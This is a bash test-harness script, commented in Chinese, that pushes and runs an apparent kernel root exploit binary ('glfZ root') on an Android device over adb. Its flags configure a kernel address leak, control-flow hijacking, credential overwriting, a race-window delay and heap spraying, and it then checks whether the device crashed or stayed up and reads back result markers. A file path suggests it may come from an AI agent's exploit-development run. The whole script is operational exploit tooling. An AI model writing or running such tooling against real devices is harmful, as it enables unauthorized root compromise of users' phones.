#!/bin/bash
# stage7（a482）：T2_DELAY=500 窗口 + CLEAN_PS 喷涂 + PS_MARK —— 抓实测 bits/waiter/lk 与 sb
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/data/deepseek_harness_projects/dsh-go-repos/tmp/root/bin/glf.p106}
ENVS="G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_VERIFY=1 G12_W_TIMEOUT_MS=30000 G12_W_TIMEOUT_ABS=1 G12_CLEAN1=1 G12_HIJACK=1  G12_FIX_OPEN=1 G12_HIJ_TGT_ABS=0xdead0000 G12_HIJ_VAL_ABS=0x0 G12_CRED=1 G12_CRED_HEUR=1 G12_CRED_NOTASK=1 G12_GU_SAMPLE=1 G12_W_VERIFY=1 G12_OWNER_TASK=1 G12_WTASK_ZERO=1 G12_TASK_FROM_CUR=1 G12_PIN_CPU=1 G12_FX4_VERIFY=1 G12_SSM_SRC=192.168.31.142 G12_SSM_JOIN=1 G12_MCAST_OPT=43  G12_T2_DELAY=500 G12_T2_FOREVER=1 G12_TRIG_N=1 G12_TRIG_THREAD=1 G12_PARK_SPIN=1 G12_PARK_FOREVER=1 G12_NO_EXIT=1 G12_MARK_SD=1"
wait_up(){ for i in $(seq 1 60); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && [ "$U" -gt 15 ] 2>/dev/null && { echo "$U"; return 0; }; sleep 10; done; return 1; }
U0=$(wait_up) || { echo "no device"; exit 0; }
[ -f "$BIN" ] || { echo "BIN missing"; exit 1; }
timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
echo "md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
timeout 90 $ADB shell "cd /data/local/tmp && $ENVS timeout 30 ./glfZ root" >/dev/null 2>&1
sleep 3
U1=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
V="CRASH"; [ -n "$U1" ] && [ "$U1" -gt "$U0" ] 2>/dev/null && V="ALIVE"
echo "[stage7] $V U0=$U0 U1=${U1:-none}"
P=$(timeout 10 $ADB shell 'pidof glfZ' 2>/dev/null|tr -d '\r')
[ -n "$P" ] && echo "  alive pid=$P comm=$(timeout 10 $ADB shell "cat /proc/$P/comm 2>/dev/null" 2>/dev/null|tr -d '\r')"
for t in 1 2 3 4 5 6; do
  M=$(timeout 12 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
  [ -n "$M" ] && { echo "  marks: $M"; break; }
  timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1; sleep 12
done
